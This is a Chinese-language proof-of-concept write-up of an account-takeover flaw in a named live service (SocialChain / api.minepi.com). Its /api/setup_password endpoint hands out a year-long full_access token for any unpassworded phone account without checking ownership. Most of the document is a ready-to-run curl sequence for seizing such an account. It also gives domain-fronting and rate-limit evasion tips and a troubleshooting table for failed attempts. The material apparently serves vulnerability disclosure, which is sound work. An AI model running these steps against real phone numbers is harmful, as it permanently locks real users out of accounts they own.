# SocialChain /api/setup_password 无手机号所有权验证 → 抢占未设密码账号

## 0. 原理 / 适用面

手机号注册链分两步：

1. `POST /api/users/phone {"phone_number":"+E164"}` —— 纯号码 upsert：不存在则创建账号记录，存在则回显其自增 id，全程无短信验证。
2. `POST /api/setup_password {"phone_number","password","email"}` —— 设置密码并签发 Bearer。

第 2 步**不要求任何证明手机号归属的凭据**：无短信 OTP、无邮箱验证、无 captcha、无 token。只要该号码对应一个「尚未设置密码」的账号，就返回 `scope=full_access` 的 Bearer（约 1 年有效），且账号的 `phone_verification` 仍是 `unverified`。

因此：知道他人手机号 → `/users/phone` upsert → `/setup_password` 设置密码 → 拿到该账号 full_access。原用户此后 `setup_password` 返回 400，无法再设密码。属登录面账号抢占。

## 1. 前置条件

- 目标账号处于「手机号已注册但从未设置密码」状态（Pi 手机号注册流程中 `/users/phone` 之后、`setup_password` 之前的大批账号即处于此状态）。
- 知道目标 E.164 手机号。
- 无需任何 token / 短信码 / 邮箱验证 / captcha。
- base：`https://socialchain.app/api`，等价 `https://api.minepi.com/api`；若 SNI 被重置用域前置：
  ```bash
  curl --noproxy '*' --resolve example.com:443:<LB_IP> https://example.com/api/... -H 'Host: api.minepi.com'
  ```

## 2. 复现

```bash
BASE='https://socialchain.app/api'
PHONE='+<E164>'

# ① 无凭据 upsert 账号（对存量未设密码账号直接命中）
curl -sS --noproxy '*' -X POST "$BASE/users/phone" \
  -H 'Content-Type: application/json' \
  --data "{\"phone_number\":\"$PHONE\"}"
# → 200 {"id":<ID>,"phone_number":"...","continue_in_webview_ui":{"path":"/signin/phone-number-password",...}}

# ② 无凭据设置密码 → full_access Bearer
curl -sS --noproxy '*' -X POST "$BASE/setup_password" \
  -H 'Content-Type: application/json' \
  --data "{\"phone_number\":\"$PHONE\",\"password\":\"<NEW_PASS>\",\"email\":\"<任意邮箱>\"}"
# → 200 {"credentials":{"access_token":"<TOKEN>","token_type":"Bearer",
#        "expires_in":31557600,"scope":"full_access"},
#        "user":{"id":<ID>,"phone_verification":"unverified",...}}

# ③ 验令牌
curl -sS --noproxy '*' "$BASE/me" -H 'Authorization: Bearer <TOKEN>'
# → 200 {"profile":{"id":<ID>,"phone_verification":"unverified",...}}

# ④ 覆盖性确认
# 同号再次 setup_password → 400 {"error":"User has already setup a password. Password setup not authorized."}
```

## 3. 判据

1. `/users/phone` 无 token/captcha 返回 200 与账号 id。
2. `/setup_password` 无任何验证凭据返回 200，`scope == "full_access"`，`expires_in` 约 31557600。
3. 该 token 能读 `/api/me`，profile.id 与第 1 步 id 一致。
4. `phone_verification` 仍为 `unverified`（证明验证确实没做，不是通过了验证）。
5. 同号二次设置 → 400 already setup（不可覆盖，但密码已被抢占者掌握）。
6. 对照：未先 `/users/phone` 的号码直接 setup_password → 500（说明必须先有账号记录，upsert 即可创建）。

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 500 "An unexpected error occurred" | 该号码在平台没有账号记录 | 先 POST /users/phone upsert |
| 400 "User has already setup a password" | 目标已设密码 | 该账号不能走此路径 |
| /users/phone 返回 captcha 挑战 | 高频触发频控 | 降速、串行、每次间隔数秒 |
| 401/代理页/假回显 | 本地代理按 Host 分流 | `--noproxy '*'` 或域前置直连 |
| setup_password 200 但 token 403 | 可能拿到的是受限 scope | 检查 credentials.scope 是否 full_access |

## 5. 影响边界与合规

- 账号抢占：拿到 full_access 即完整登录态，可读/改该账号资料，并作为后续越权的上游身份。
- 不可逆：设置后原用户无法再设密码（除非平台侧重置）。
- 验证时只用自建号码/一次性邮箱，**不要对真实用户号码操作**；token/密码按凭据处理，不入库原文。
